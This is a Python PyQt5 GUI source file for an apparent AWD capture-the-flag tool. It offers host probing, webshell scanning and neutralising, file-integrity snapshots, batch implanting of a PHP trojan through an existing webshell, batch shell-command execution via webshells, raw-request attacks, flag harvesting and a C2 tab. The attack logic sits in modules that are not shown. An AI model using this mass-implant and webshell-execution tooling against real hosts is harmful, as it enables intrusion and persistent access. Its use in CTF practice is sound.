import os
import socket
import threading
from PyQt5.QtWidgets import (
    QMainWindow, QWidget, QTabWidget, QVBoxLayout, QHBoxLayout,
    QLabel, QLineEdit, QPushButton, QTextEdit, QFileDialog,
    QGroupBox, QFormLayout, QSpinBox, QCheckBox, QTableWidget,
    QTableWidgetItem, QHeaderView, QSplitter, QComboBox, QProgressBar,
    QMessageBox
)
from PyQt5.QtCore import Qt, QThread, pyqtSignal, QObject
from PyQt5.QtGui import QFont, QColor

from core.ssh_ops import SSHClient
from core.scanner import scan_remote, neutralize_webshell
from core.attacker import batch_attack, generate_ip_list
from core.snapshot import take_snapshot, compare_snapshot, save_snapshot, load_snapshot
from core.raw_attack import parse_raw_request, batch_attack_raw
from core.implant import batch_implant, exec_webshell
from gui.ag0_tab import Ag0Tab


# ── Worker signals ──────────────────────────────────────────────────────────
class WorkerSignals(QObject):
    log = pyqtSignal(str)
    done = pyqtSignal()
    progress = pyqtSignal(int)
    scan_results = pyqtSignal(list)
    alive_ips = pyqtSignal(list)
    shell_result = pyqtSignal(str, str, str, int)  # ip, stdout, stderr, exit_code


# ── SSH Scan Worker ──────────────────────────────────────────────────────────
class ScanFixWorker(QThread):
    def __init__(self, cfg, web_root, auto_neutralize):
        super().__init__()
        self.cfg = cfg
        self.web_root = web_root
        self.auto_neutralize = auto_neutralize
        self.signals = WorkerSignals()

    def run(self):
        log = self.signals.log.emit
        try:
            ssh = SSHClient(**self.cfg)
            ssh.connect()
            log(f"[+] SSH 连接成功: {self.cfg['host']}")

            results = scan_remote(ssh, self.web_root, log_fn=log)
            log(f"\n[*] 扫描完成，共发现 {len(results)} 个可疑文件")

            for r in results:
                log(f"\n  文件: {r.web_path}")
                if r.matches:
                    log(f"  特征: {', '.join(r.matches)}")
                if r.param:
                    log(f"  参数: {r.method}['{r.param}']")
                if r.is_hidden:
                    log(f"  警告: 隐藏文件名")
                if self.auto_neutralize:
                    ok = neutralize_webshell(ssh, r.path)
                    log(f"  注释处理: {'成功' if ok else '失败'}")

            self.signals.scan_results.emit(results)
            ssh.close()
        except Exception as e:
            log(f"[-] 错误: {e}")
        self.signals.done.emit()


# ── Implant Worker ──────────────────────────────────────────────────────────
class ImplantWorker(QThread):
    def __init__(self, ips, port, shell_web_path, shell_method, shell_param,
                 implant_content, implant_remote_path, also_get_flag, flag_path, timeout, workers):
        super().__init__()
        self.ips = ips
        self.port = port
        self.shell_web_path = shell_web_path
        self.shell_method = shell_method
        self.shell_param = shell_param
        self.implant_content = implant_content
        self.implant_remote_path = implant_remote_path
        self.also_get_flag = also_get_flag
        self.flag_path = flag_path
        self.timeout = timeout
        self.workers = workers
        self.signals = WorkerSignals()
        self._results = []

    def run(self):
        log = self.signals.log.emit
        total = len(self.ips)
        done = [0]

        def on_progress(r):
            done[0] += 1
            pct = int(done[0] / total * 100)
            self.signals.progress.emit(pct)
            if r.success:
                flag_str = f"  FLAG: {r.flag}" if r.flag else ""
                log(f"[+] {r.ip}:{r.port}  植入成功{flag_str}")
            else:
                log(f"[-] {r.ip}:{r.port}  失败: {r.error[:60]}")

        log(f"[*] 开始批量植入，目标 {total} 个 IP ...")
        log(f"    利用: {self.shell_web_path} ({self.shell_method}['{self.shell_param}'])")
        log(f"    植入到: {self.implant_remote_path}\n")
        self._results = batch_implant(
            self.ips, self.port,
            self.shell_web_path, self.shell_method, self.shell_param,
            self.implant_content, self.implant_remote_path,
            self.also_get_flag, self.flag_path, self.timeout, self.workers, on_progress,
        )
        success = sum(1 for r in self._results if r.success)
        log(f"\n[*] 完成: {success}/{total} 植入成功")
        self.signals.done.emit()


# ── Attack Worker ───────────────────────────────────────────────────────────
class AttackWorker(QThread):
    def __init__(self, ips, port, custom_path, custom_param, flag_path, timeout, workers):
        super().__init__()
        self.ips = ips
        self.port = port
        self.custom_path = custom_path
        self.custom_param = custom_param
        self.flag_path = flag_path
        self.timeout = timeout
        self.workers = workers
        self.signals = WorkerSignals()
        self._results = []

    def run(self):
        log = self.signals.log.emit
        total = len(self.ips)
        done = [0]

        def on_progress(r):
            done[0] += 1
            pct = int(done[0] / total * 100)
            self.signals.progress.emit(pct)
            if r.success:
                flags_str = ' | '.join(r.flags)
                log(f"[+] {r.ip}:{r.port}  FLAG: {flags_str}")
            else:
                log(f"[ ] {r.ip}:{r.port}  无结果")

        log(f"[*] 开始批量攻击，目标 {total} 个 IP ...")
        self._results = batch_attack(
            self.ips, self.port,
            custom_path=self.custom_path,
            custom_param=self.custom_param,
            flag_path=self.flag_path,
            timeout=self.timeout,
            max_workers=self.workers,
            progress_fn=on_progress,
        )
        success = sum(1 for r in self._results if r.success)
        log(f"\n[*] 完成: {success}/{total} 成功拿到 flag")
        self.signals.done.emit()


# ── Raw Attack Worker ────────────────────────────────────────────────────────
class RawAttackWorker(QThread):
    def __init__(self, ips, port, method, path, headers, body, use_ssl, timeout, workers):
        super().__init__()
        self.ips = ips
        self.port = port
        self.method = method
        self.path = path
        self.headers = headers
        self.body = body
        self.use_ssl = use_ssl
        self.timeout = timeout
        self.workers = workers
        self.signals = WorkerSignals()
        self._results = []

    def run(self):
        log = self.signals.log.emit
        total = len(self.ips)
        done = [0]

        def on_progress(r):
            done[0] += 1
            pct = int(done[0] / total * 100)
            self.signals.progress.emit(pct)
            if r.success:
                flags_str = ' | '.join(r.flags)
                log(f"[+] {r.ip}:{r.port}  FLAG: {flags_str}")
            else:
                status = r.status_code[:40] if r.status_code else r.error[:60]
                log(f"[ ] {r.ip}:{r.port}  {status}")

        log(f"[*] 原始请求包批量攻击，目标 {total} 个 IP ...")
        log(f"    {self.method} {self.path}")
        self._results = batch_attack_raw(
            self.ips, self.port, self.method, self.path,
            self.headers, self.body, self.use_ssl,
            self.timeout, self.workers, on_progress,
        )
        success = sum(1 for r in self._results if r.success)
        log(f"\n[*] 完成: {success}/{total} 成功拿到 flag")
        self.signals.done.emit()


# ── Snapshot Worker ──────────────────────────────────────────────────────────
class SnapshotWorker(QThread):
    def __init__(self, cfg, web_root, mode, baseline, save_path):
        super().__init__()
        self.cfg = cfg
        self.web_root = web_root
        self.mode = mode          # 'take' or 'compare'
        self.baseline = baseline
        self.save_path = save_path
        self.signals = WorkerSignals()
        self.result_snapshot = None

    def run(self):
        log = self.signals.log.emit
        try:
            ssh = SSHClient(**self.cfg)
            ssh.connect()
            log(f"[+] SSH 连接成功: {self.cfg['host']}")
            if self.mode == 'take':
                snap = take_snapshot(ssh, self.web_root, log_fn=log)
                self.result_snapshot = snap
                if self.save_path:
                    save_snapshot(snap, self.save_path)
                    log(f"[+] 快照已保存到: {self.save_path}")
            else:
                diff = compare_snapshot(ssh, self.baseline, self.web_root, log_fn=log)
                if diff.has_changes:
                    log("\n[!] 检测到文件变化，建议立即检查以上文件")
                else:
                    log("\n[*] 文件完整性正常")
            ssh.close()
        except Exception as e:
            log(f"[-] 错误: {e}")
        self.signals.done.emit()


# ── History-aware input line ─────────────────────────────────────────────────
class HistoryLineEdit(QLineEdit):
    """QLineEdit with Up/Down arrow command history."""
    def __init__(self, parent=None):
        super().__init__(parent)
        self._history = []
        self._pos = -1

    def push(self, cmd: str):
        if cmd and (not self._history or self._history[-1] != cmd):
            self._history.append(cmd)
        self._pos = -1

    def keyPressEvent(self, event):
        from PyQt5.QtCore import Qt as _Qt
        if event.key() == _Qt.Key_Up:
            if self._history:
                self._pos = min(self._pos + 1, len(self._history) - 1)
                self.setText(self._history[-(self._pos + 1)])
            return
        if event.key() == _Qt.Key_Down:
            if self._pos > 0:
                self._pos -= 1
                self.setText(self._history[-(self._pos + 1)])
            elif self._pos == 0:
                self._pos = -1
                self.clear()
            return
        super().keyPressEvent(event)


# ── Batch Shell Worker (HTTP via webshell) ────────────────────────────────────
class BatchShellWorker(QThread):
    """Run a shell command on multiple hosts via implanted webshell (HTTP)."""
    def __init__(self, ips, port, shell_path, shell_method, shell_param,
                 cmd, timeout, workers):
        super().__init__()
        self.ips = ips
        self.port = port
        self.shell_path = shell_path
        self.shell_method = shell_method
        self.shell_param = shell_param
        self.cmd = cmd
        self.timeout = timeout
        self.workers = workers
        self.signals = WorkerSignals()

    def run(self):
        import concurrent.futures
        total = len(self.ips)
        done = [0]
        lock = threading.Lock()

        def _do(ip):
            try:
                text, status = exec_webshell(
                    ip, self.port, self.shell_path,
                    self.shell_method, self.shell_param,
                    self.cmd, self.timeout,
                )
                if status == 200:
                    self.signals.shell_result.emit(ip, text, '', status)
                else:
                    self.signals.shell_result.emit(ip, '', f'HTTP {status}', status)
            except Exception as e:
                self.signals.shell_result.emit(ip, '', str(e), -1)
            with lock:
                done[0] += 1
                self.signals.progress.emit(int(done[0] / total * 100))

        with concurrent.futures.ThreadPoolExecutor(max_workers=self.workers) as ex:
            list(ex.map(_do, self.ips))

        self.signals.done.emit()


# ── Probe Worker ──────────────────────────────────────────────────────────────
class ProbeWorker(QThread):
    def __init__(self, ips, port, timeout, workers):
        super().__init__()
        self.ips = ips
        self.port = port
        self.timeout = timeout
        self.workers = workers
        self.signals = WorkerSignals()

    def run(self):
        log = self.signals.log.emit
        total = len(self.ips)
        alive = []
        done = [0]
        lock = threading.Lock()

        def _probe(ip):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(self.timeout)
                s.connect((ip, self.port))
                s.close()
                return True
            except Exception:
                return False

        def _do(ip):
            ok = _probe(ip)
            with lock:
                done[0] += 1
                pct = int(done[0] / total * 100)
                self.signals.progress.emit(pct)
                if ok:
                    alive.append(ip)
                    log(f"[+] {ip}:{self.port}  存活")

        import concurrent.futures
        with concurrent.futures.ThreadPoolExecutor(max_workers=self.workers) as ex:
            list(ex.map(_do, self.ips))

        log(f"\n[*] 探测完成: {len(alive)}/{total} 存活")
        self.signals.alive_ips.emit(alive)
        self.signals.done.emit()


# ── Helpers ─────────────────────────────────────────────────────────────────
def _group(title, layout):
    g = QGroupBox(title)
    g.setLayout(layout)
    return g


def _btn(label, color=None):
    b = QPushButton(label)
    if color:
        b.setStyleSheet(f"background:{color};color:white;font-weight:bold;padding:6px 14px;border-radius:4px;")
    else:
        b.setStyleSheet("padding:6px 14px;border-radius:4px;")
    return b


def _log_box():
    t = QTextEdit()
    t.setReadOnly(True)
    t.setFont(QFont("Consolas", 9))
    t.setStyleSheet("background:#1e1e1e;color:#d4d4d4;")
    return t


# ── Main Window ──────────────────────────────────────────────────────────────
class MainWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("AWD 一键工具")
        self.resize(1000, 720)
        self._worker = None
        self._baseline = {}
        self._running_workers = set()
        self._scan_results = []  # store scan results for implant tab

        tabs = QTabWidget()
        tabs.addTab(self._build_probe_tab(), "📡 存活探测")
        tabs.addTab(self._build_fix_tab(), "🛡 扫描 & 修复")
        tabs.addTab(self._build_implant_tab(), "🚀 权限维持")
        tabs.addTab(self._build_attack_tab(), "⚔ 批量攻击")
        tabs.addTab(self._build_raw_tab(), "📦 自定义请求包")
        tabs.addTab(self._build_shell_tab(), "💻 批量执行")
        tabs.addTab(self._build_snapshot_tab(), "📸 文件监控")
        self.ag0_tab = Ag0Tab()
        tabs.addTab(self.ag0_tab, "🎯 Ag0 C2")

        self.setCentralWidget(tabs)
        self.setStyleSheet("QGroupBox{font-weight:bold;margin-top:8px;}"
                           "QGroupBox::title{subcontrol-origin:margin;left:8px;}")

    def closeEvent(self, event):
        self.ag0_tab.cleanup()
        event.accept()

    def _guard_start(self, key: str) -> bool:
        """Returns True if this task can start (not already running)."""
        if key in self._running_workers:
            QMessageBox.warning(self, "提示", "任务正在执行中，请等待完成")
            return False
        self._running_workers.add(key)
        return True

    def _guard_done(self, key: str):
        self._running_workers.discard(key)

    # ── Probe Tab ─────────────────────────────────────────────────────────────
    def _build_probe_tab(self):
        w = QWidget()
        main = QHBoxLayout(w)
        left = QVBoxLayout()
        right = QVBoxLayout()

        cfg_form = QFormLayout()
        self.p_subnet  = QLineEdit("10.0.0.1-30")
        self.p_exclude = QLineEdit(); self.p_exclude.setPlaceholderText("排除IP，逗号分隔（如自己的靶机）")
        self.p_port    = QSpinBox(); self.p_port.setRange(1, 65535); self.p_port.setValue(80)
        self.p_timeout = QSpinBox(); self.p_timeout.setRange(1, 30); self.p_timeout.setValue(2)
        self.p_workers = QSpinBox(); self.p_workers.setRange(1, 200); self.p_workers.setValue(50)
        cfg_form.addRow("IP 范围:", self.p_subnet)
        cfg_form.addRow("排除 IP:", self.p_exclude)
        cfg_form.addRow("探测端口:", self.p_port)
        cfg_form.addRow("超时(秒):", self.p_timeout)
        cfg_form.addRow("并发数:", self.p_workers)
        left.addWidget(_group("探测配置", cfg_form))

        self.p_progress = QProgressBar(); self.p_progress.setValue(0)
        left.addWidget(self.p_progress)

        btn_probe = _btn("开始探测", "#1976D2")
        btn_probe.clicked.connect(self._run_probe)
        left.addWidget(btn_probe)

        btn_push = _btn("一键推送存活IP到所有目标框", "#2e7d32")
        btn_push.clicked.connect(self._push_alive_ips)
        left.addWidget(btn_push)

        left.addWidget(QLabel("存活主机列表:"))
        self.p_alive_list = QTextEdit()
        self.p_alive_list.setReadOnly(True)
        self.p_alive_list.setFont(QFont("Consolas", 9))
        self.p_alive_list.setStyleSheet("background:#1e1e1e;color:#98c379;")
        self.p_alive_list.setPlaceholderText("探测完成后显示存活IP...")
        left.addWidget(self.p_alive_list)

        self.probe_log = _log_box()
        right.addWidget(QLabel("探测日志:"))
        right.addWidget(self.probe_log)

        main.addLayout(left, 2)
        main.addLayout(right, 3)
        return w

    def _run_probe(self):
        if not self._guard_start('probe'):
            return
        self.probe_log.clear()
        self.p_alive_list.clear()
        self.p_progress.setValue(0)
        self._probe_alive = []
        ips = generate_ip_list(self.p_subnet.text().strip(), self.p_exclude.text().strip())
        if not ips:
            QMessageBox.warning(self, "错误", "IP 列表为空，请检查格式")
            self._guard_done('probe')
            return
        self.probe_log.append(f"[*] 开始探测 {len(ips)} 个目标，端口 {self.p_port.value()} ...")
        self._probe_worker = ProbeWorker(
            ips=ips,
            port=self.p_port.value(),
            timeout=self.p_timeout.value(),
            workers=self.p_workers.value(),
        )
        self._probe_worker.signals.log.connect(lambda m: self.probe_log.append(m))
        self._probe_worker.signals.progress.connect(self.p_progress.setValue)
        self._probe_worker.signals.alive_ips.connect(self._on_probe_done)
        self._probe_worker.signals.done.connect(lambda: self._guard_done('probe'))
        self._probe_worker.start()

    def _on_probe_done(self, alive):
        self._probe_alive = alive
        self.p_alive_list.setPlainText('\n'.join(alive))

    def _push_alive_ips(self):
        if not getattr(self, '_probe_alive', []):
            QMessageBox.information(self, "提示", "暂无存活IP，请先执行探测")
            return
        ip_text = '\n'.join(self._probe_alive)
        self.i_ip_list.setPlainText(ip_text)
        self.a_ip_list.setPlainText(ip_text)
        self.r_ip_list.setPlainText(ip_text)
        QMessageBox.information(self, "已推送",
            f"已将 {len(self._probe_alive)} 个存活IP推送到：权限维持 / 批量攻击 / 自定义请求包")

    # ── Fix Tab ───────────────────────────────────────────────────────────────
    def _build_fix_tab(self):
        w = QWidget()
        main = QHBoxLayout(w)
        left = QVBoxLayout()
        right = QVBoxLayout()

        # SSH config
        ssh_form = QFormLayout()
        self.f_host = QLineEdit("192.168.1.1")
        self.f_port = QSpinBox(); self.f_port.setRange(1, 65535); self.f_port.setValue(22)
        self.f_user = QLineEdit("root")
        self.f_pass = QLineEdit(); self.f_pass.setEchoMode(QLineEdit.Password)
        self.f_key  = QLineEdit(); self.f_key.setPlaceholderText("可选，私钥路径")
        self.f_root = QLineEdit("/var/www/html")
        ssh_form.addRow("靶机 IP:", self.f_host)
        ssh_form.addRow("SSH 端口:", self.f_port)
        ssh_form.addRow("用户名:", self.f_user)
        ssh_form.addRow("密码:", self.f_pass)
        ssh_form.addRow("私钥路径:", self.f_key)
        ssh_form.addRow("Web 根目录:", self.f_root)
        left.addWidget(_group("SSH 连接", ssh_form))

        scan_form = QFormLayout()
        self.f_auto_neutralize = QCheckBox("自动注释处理可疑文件"); self.f_auto_neutralize.setChecked(True)
        self.f_auto_implant = QCheckBox("扫描后自动触发批量植入"); self.f_auto_implant.setChecked(False)
        scan_form.addRow(self.f_auto_neutralize)
        scan_form.addRow(self.f_auto_implant)
        left.addWidget(_group("扫描选项", scan_form))

        btn_run = _btn("一键扫描 & 修复", "#1976D2")
        btn_run.clicked.connect(self._run_fix)
        left.addWidget(btn_run)

        # Scan results table
        self.f_table = QTableWidget(0, 4)
        self.f_table.setHorizontalHeaderLabels(["Web路径", "方法", "参数名", "特征"])
        self.f_table.horizontalHeader().setSectionResizeMode(QHeaderView.Stretch)
        self.f_table.setSelectionBehavior(QTableWidget.SelectRows)
        left.addWidget(QLabel("扫描结果（可选中用于权限维持Tab）:"))
        left.addWidget(self.f_table)

        btn_use = _btn("将选中项填入权限维持Tab", "#e65100")
        btn_use.clicked.connect(self._fill_implant_from_scan)
        left.addWidget(btn_use)

        self.fix_log = _log_box()
        right.addWidget(QLabel("执行日志:"))
        right.addWidget(self.fix_log)

        main.addLayout(left, 2)
        main.addLayout(right, 3)
        return w

    # ── Implant Tab ──────────────────────────────────────────────────────────
    def _build_implant_tab(self):
        w = QWidget()
        main = QHBoxLayout(w)
        left = QVBoxLayout()
        right = QVBoxLayout()

        # Known shell info (auto-filled from scan or manual)
        shell_form = QFormLayout()
        self.i_shell_path   = QLineEdit(); self.i_shell_path.setPlaceholderText("如 /common/.shell.php")
        self.i_shell_method = QComboBox(); self.i_shell_method.addItems(["POST", "GET", "REQUEST"])
        self.i_shell_param  = QLineEdit(); self.i_shell_param.setPlaceholderText("如 cmd")
        shell_form.addRow("已知 Webshell 路径:", self.i_shell_path)
        shell_form.addRow("请求方法:", self.i_shell_method)
        shell_form.addRow("参数名:", self.i_shell_param)
        left.addWidget(_group("利用的 Webshell（题目自带）", shell_form))

        # Implant config
        imp_form = QFormLayout()
        self.i_implant_path = QLineEdit("/var/www/html/images/.cache.php")
        self.i_implant_file = QLineEdit(); self.i_implant_file.setPlaceholderText("本地 PHP 文件路径")
        btn_browse_imp = _btn("浏览")
        btn_browse_imp.clicked.connect(lambda: self._browse(self.i_implant_file))
        hl = QHBoxLayout(); hl.addWidget(self.i_implant_file); hl.addWidget(btn_browse_imp)
        self.i_get_flag = QCheckBox("同时获取 flag"); self.i_get_flag.setChecked(True)
        self.i_flag_path = QLineEdit("/flag"); self.i_flag_path.setPlaceholderText("如 /flag 或 /flag.txt")
        imp_form.addRow("植入远程路径:", self.i_implant_path)
        imp_form.addRow("本地木马文件:", hl)
        imp_form.addRow(self.i_get_flag)
        imp_form.addRow("Flag 路径:", self.i_flag_path)
        left.addWidget(_group("植入配置", imp_form))

        # Target config
        tgt_grp = QGroupBox("目标配置")
        tgt_lay = QVBoxLayout(tgt_grp)
        port_row = QHBoxLayout()
        self.i_port    = QSpinBox(); self.i_port.setRange(1, 65535); self.i_port.setValue(80)
        self.i_timeout = QSpinBox(); self.i_timeout.setRange(1, 60); self.i_timeout.setValue(8)
        self.i_workers = QSpinBox(); self.i_workers.setRange(1, 100); self.i_workers.setValue(20)
        port_row.addWidget(QLabel("Web 端口:"))
        port_row.addWidget(self.i_port)
        port_row.addWidget(QLabel("超时:"))
        port_row.addWidget(self.i_timeout)
        port_row.addWidget(QLabel("并发:"))
        port_row.addWidget(self.i_workers)
        port_row.addStretch()
        tgt_lay.addLayout(port_row)
        tgt_lay.addWidget(QLabel("目标 IP 列表（每行一个）:"))
        self.i_ip_list = QTextEdit()
        self.i_ip_list.setMaximumHeight(100)
        self.i_ip_list.setFont(QFont("Consolas", 9))
        self.i_ip_list.setPlaceholderText("10.0.0.1\n10.0.0.2\n...")
        tgt_lay.addWidget(self.i_ip_list)
        left.addWidget(tgt_grp)

        self.i_progress = QProgressBar(); self.i_progress.setValue(0)
        left.addWidget(self.i_progress)

        btn_implant = _btn("批量植入", "#c62828")
        btn_implant.clicked.connect(self._run_implant)
        left.addWidget(btn_implant)

        btn_copy_imp = _btn("复制所有 Flag")
        btn_copy_imp.clicked.connect(self._copy_implant_flags)
        left.addWidget(btn_copy_imp)

        self.imp_log = _log_box()
        right.addWidget(QLabel("植入日志:"))
        right.addWidget(self.imp_log)

        main.addLayout(left, 2)
        main.addLayout(right, 3)
        return w

    # ── Attack Tab ───────────────────────────────────────────────────────────
    def _build_attack_tab(self):
        w = QWidget()
        main = QHBoxLayout(w)
        left = QVBoxLayout()
        right = QVBoxLayout()

        atk_form = QFormLayout()
        self.a_path    = QLineEdit(); self.a_path.setPlaceholderText("自定义 webshell 路径（可选）")
        self.a_param   = QLineEdit(); self.a_param.setPlaceholderText("GET 参数名（如 cmd）")
        self.a_flag_path = QLineEdit("/flag"); self.a_flag_path.setPlaceholderText("如 /flag 或 /flag.txt")
        self.a_timeout = QSpinBox(); self.a_timeout.setRange(1, 60); self.a_timeout.setValue(8)
        self.a_workers = QSpinBox(); self.a_workers.setRange(1, 100); self.a_workers.setValue(20)
        atk_form.addRow("Webshell 路径:", self.a_path)
        atk_form.addRow("参数名:", self.a_param)
        atk_form.addRow("Flag 路径:", self.a_flag_path)
        atk_form.addRow("超时(秒):", self.a_timeout)
        atk_form.addRow("并发数:", self.a_workers)
        left.addWidget(_group("攻击配置", atk_form))

        tgt_grp = QGroupBox("目标配置")
        tgt_lay = QVBoxLayout(tgt_grp)
        port_row2 = QHBoxLayout()
        self.a_port = QSpinBox(); self.a_port.setRange(1, 65535); self.a_port.setValue(80)
        port_row2.addWidget(QLabel("Web 端口:"))
        port_row2.addWidget(self.a_port)
        port_row2.addStretch()
        tgt_lay.addLayout(port_row2)
        tgt_lay.addWidget(QLabel("目标 IP 列表（每行一个）:"))
        self.a_ip_list = QTextEdit()
        self.a_ip_list.setMaximumHeight(100)
        self.a_ip_list.setFont(QFont("Consolas", 9))
        self.a_ip_list.setPlaceholderText("10.0.0.1\n10.0.0.2\n...")
        tgt_lay.addWidget(self.a_ip_list)
        left.addWidget(tgt_grp)

        self.a_progress = QProgressBar(); self.a_progress.setValue(0)
        left.addWidget(self.a_progress)

        btn_atk = _btn("开始批量攻击", "#c62828")
        btn_atk.clicked.connect(self._run_attack)
        left.addWidget(btn_atk)

        btn_copy = _btn("复制所有 Flag")
        btn_copy.clicked.connect(self._copy_flags)
        left.addWidget(btn_copy)
        left.addStretch()

        self.atk_log = _log_box()
        right.addWidget(QLabel("攻击日志:"))
        right.addWidget(self.atk_log)

        main.addLayout(left, 2)
        main.addLayout(right, 3)
        return w

    # ── Actions ──────────────────────────────────────────────────────────────
    def _browse(self, line_edit):
        path, _ = QFileDialog.getOpenFileName(self, "选择文件")
        if path:
            line_edit.setText(path)

    def _parse_ip_list(self, text_edit) -> list:
        """Parse IPs from a QTextEdit (one per line or comma-separated)."""
        text = text_edit.toPlainText().strip()
        ips = []
        for part in text.replace(',', '\n').splitlines():
            ip = part.strip()
            if ip:
                ips.append(ip)
        return ips

    def _run_fix(self):
        if not self._guard_start('fix'):
            return
        self.fix_log.clear()
        self.f_table.setRowCount(0)
        cfg = dict(
            host=self.f_host.text().strip(),
            port=self.f_port.value(),
            username=self.f_user.text().strip(),
            password=self.f_pass.text() or None,
            key_path=self.f_key.text().strip() or None,
        )
        self._worker = ScanFixWorker(
            cfg=cfg,
            web_root=self.f_root.text().strip(),
            auto_neutralize=self.f_auto_neutralize.isChecked(),
        )
        self._worker.signals.log.connect(lambda m: self.fix_log.append(m))
        self._worker.signals.scan_results.connect(self._on_scan_results)
        self._worker.signals.done.connect(lambda: (self.fix_log.append("\n[*] 任务完成"), self._guard_done('fix')))
        self._worker.start()

    def _on_scan_results(self, results):
        self._scan_results = results
        self.f_table.setRowCount(len(results))
        for i, r in enumerate(results):
            self.f_table.setItem(i, 0, QTableWidgetItem(r.web_path))
            self.f_table.setItem(i, 1, QTableWidgetItem(r.method))
            self.f_table.setItem(i, 2, QTableWidgetItem(r.param))
            self.f_table.setItem(i, 3, QTableWidgetItem(', '.join(r.matches) if r.matches else '隐藏文件'))

        # Auto-implant: pick the first result with a usable param
        if self.f_auto_implant.isChecked():
            usable = [r for r in results if r.param and r.method]
            if not usable:
                self.fix_log.append("\n[!] 自动植入：未找到可用的 webshell（缺少参数信息），请手动操作")
                return
            best = usable[0]
            self.fix_log.append(f"\n[*] 自动植入：选中 {best.web_path} {best.method}['{best.param}']")
            # Fill implant tab
            self.i_shell_path.setText(best.web_path)
            idx = self.i_shell_method.findText(best.method)
            if idx >= 0:
                self.i_shell_method.setCurrentIndex(idx)
            self.i_shell_param.setText(best.param)
            # Check implant tab prerequisites
            implant_file = self.i_implant_file.text().strip()
            if not implant_file or not os.path.isfile(implant_file):
                self.fix_log.append("[!] 自动植入：请先在权限维持Tab中选择本地木马文件，然后手动点击植入")
                return
            ips = self._parse_ip_list(self.i_ip_list)
            if not ips:
                self.fix_log.append("[!] 自动植入：权限维持Tab中 IP 范围为空，请填写后手动植入")
                return
            self.fix_log.append(f"[*] 自动植入：开始向 {len(ips)} 个目标植入...")
            self._run_implant()

    def _fill_implant_from_scan(self):
        rows = set(idx.row() for idx in self.f_table.selectedIndexes())
        if not rows:
            QMessageBox.warning(self, "提示", "请先在表格中选中一行")
            return
        row = min(rows)
        r = self._scan_results[row]
        self.i_shell_path.setText(r.web_path)
        if r.method:
            idx = self.i_shell_method.findText(r.method)
            if idx >= 0:
                self.i_shell_method.setCurrentIndex(idx)
        self.i_shell_param.setText(r.param)
        self.fix_log.append(f"\n[*] 已填入权限维持Tab: {r.web_path} {r.method}['{r.param}']")

    def _run_implant(self):
        if not self._guard_start('implant'):
            return
        shell_path = self.i_shell_path.text().strip()
        shell_param = self.i_shell_param.text().strip()
        if not shell_path or not shell_param:
            QMessageBox.warning(self, "提示", "请填写已知 Webshell 路径和参数名")
            self._guard_done('implant')
            return
        implant_file = self.i_implant_file.text().strip()
        if not implant_file or not os.path.isfile(implant_file):
            QMessageBox.warning(self, "提示", "请选择本地木马文件")
            self._guard_done('implant')
            return
        ips = self._parse_ip_list(self.i_ip_list)
        if not ips:
            QMessageBox.warning(self, "错误", "IP 列表为空")
            self._guard_done('implant')
            return

        with open(implant_file, 'r', encoding='utf-8', errors='replace') as f:
            implant_content = f.read()

        self.imp_log.clear()
        self.i_progress.setValue(0)
        self._imp_worker = ImplantWorker(
            ips=ips,
            port=self.i_port.value(),
            shell_web_path=shell_path,
            shell_method=self.i_shell_method.currentText(),
            shell_param=shell_param,
            implant_content=implant_content,
            implant_remote_path=self.i_implant_path.text().strip(),
            also_get_flag=self.i_get_flag.isChecked(),
            flag_path=self.i_flag_path.text().strip() or '/flag',
            timeout=self.i_timeout.value(),
            workers=self.i_workers.value(),
        )
        self._imp_worker.signals.log.connect(lambda m: self.imp_log.append(m))
        self._imp_worker.signals.progress.connect(self.i_progress.setValue)
        self._imp_worker.signals.done.connect(lambda: (self.imp_log.append("\n[*] 植入完成"), self._guard_done('implant')))
        self._imp_worker.start()

    def _copy_implant_flags(self):
        text = self.imp_log.toPlainText()
        import re
        flags = re.findall(r'flag\{[^}]+\}', text, re.IGNORECASE)
        if flags:
            from PyQt5.QtWidgets import QApplication
            QApplication.clipboard().setText('\n'.join(set(flags)))
            QMessageBox.information(self, "已复制", f"复制了 {len(set(flags))} 个 flag")
        else:
            QMessageBox.information(self, "提示", "暂无 flag")

    def _run_attack(self):
        if not self._guard_start('attack'):
            return
        self.atk_log.clear()
        self.a_progress.setValue(0)
        ips = self._parse_ip_list(self.a_ip_list)
        if not ips:
            QMessageBox.warning(self, "错误", "IP 列表为空，请填写目标IP")
            self._guard_done('attack')
            return
        self._atk_worker = AttackWorker(
            ips=ips,
            port=self.a_port.value(),
            custom_path=self.a_path.text().strip(),
            custom_param=self.a_param.text().strip(),
            flag_path=self.a_flag_path.text().strip() or '/flag',
            timeout=self.a_timeout.value(),
            workers=self.a_workers.value(),
        )
        self._atk_worker.signals.log.connect(lambda m: self.atk_log.append(m))
        self._atk_worker.signals.progress.connect(self.a_progress.setValue)
        self._atk_worker.signals.done.connect(lambda: (self.atk_log.append("\n[*] 攻击完成"), self._guard_done('attack')))
        self._atk_worker.start()

    def _copy_flags(self):
        text = self.atk_log.toPlainText()
        import re
        flags = re.findall(r'flag\{[^}]+\}', text, re.IGNORECASE)
        if flags:
            from PyQt5.QtWidgets import QApplication
            QApplication.clipboard().setText('\n'.join(set(flags)))
            QMessageBox.information(self, "已复制", f"复制了 {len(set(flags))} 个 flag")
        else:
            QMessageBox.information(self, "提示", "暂无 flag")

    # ── Raw Request Tab ──────────────────────────────────────────────────────
    def _build_raw_tab(self):
        w = QWidget()
        main = QHBoxLayout(w)
        left = QVBoxLayout()
        right = QVBoxLayout()

        # Target config
        tgt_grp = QGroupBox("目标配置")
        tgt_lay = QVBoxLayout(tgt_grp)
        port_row3 = QHBoxLayout()
        self.r_port    = QSpinBox(); self.r_port.setRange(1, 65535); self.r_port.setValue(80)
        self.r_ssl     = QCheckBox("使用 HTTPS")
        self.r_timeout = QSpinBox(); self.r_timeout.setRange(1, 60); self.r_timeout.setValue(8)
        self.r_workers = QSpinBox(); self.r_workers.setRange(1, 100); self.r_workers.setValue(20)
        port_row3.addWidget(QLabel("端口:"))
        port_row3.addWidget(self.r_port)
        port_row3.addWidget(self.r_ssl)
        port_row3.addWidget(QLabel("超时:"))
        port_row3.addWidget(self.r_timeout)
        port_row3.addWidget(QLabel("并发:"))
        port_row3.addWidget(self.r_workers)
        port_row3.addStretch()
        tgt_lay.addLayout(port_row3)
        tgt_lay.addWidget(QLabel("目标 IP 列表（每行一个）:"))
        self.r_ip_list = QTextEdit()
        self.r_ip_list.setMaximumHeight(100)
        self.r_ip_list.setFont(QFont("Consolas", 9))
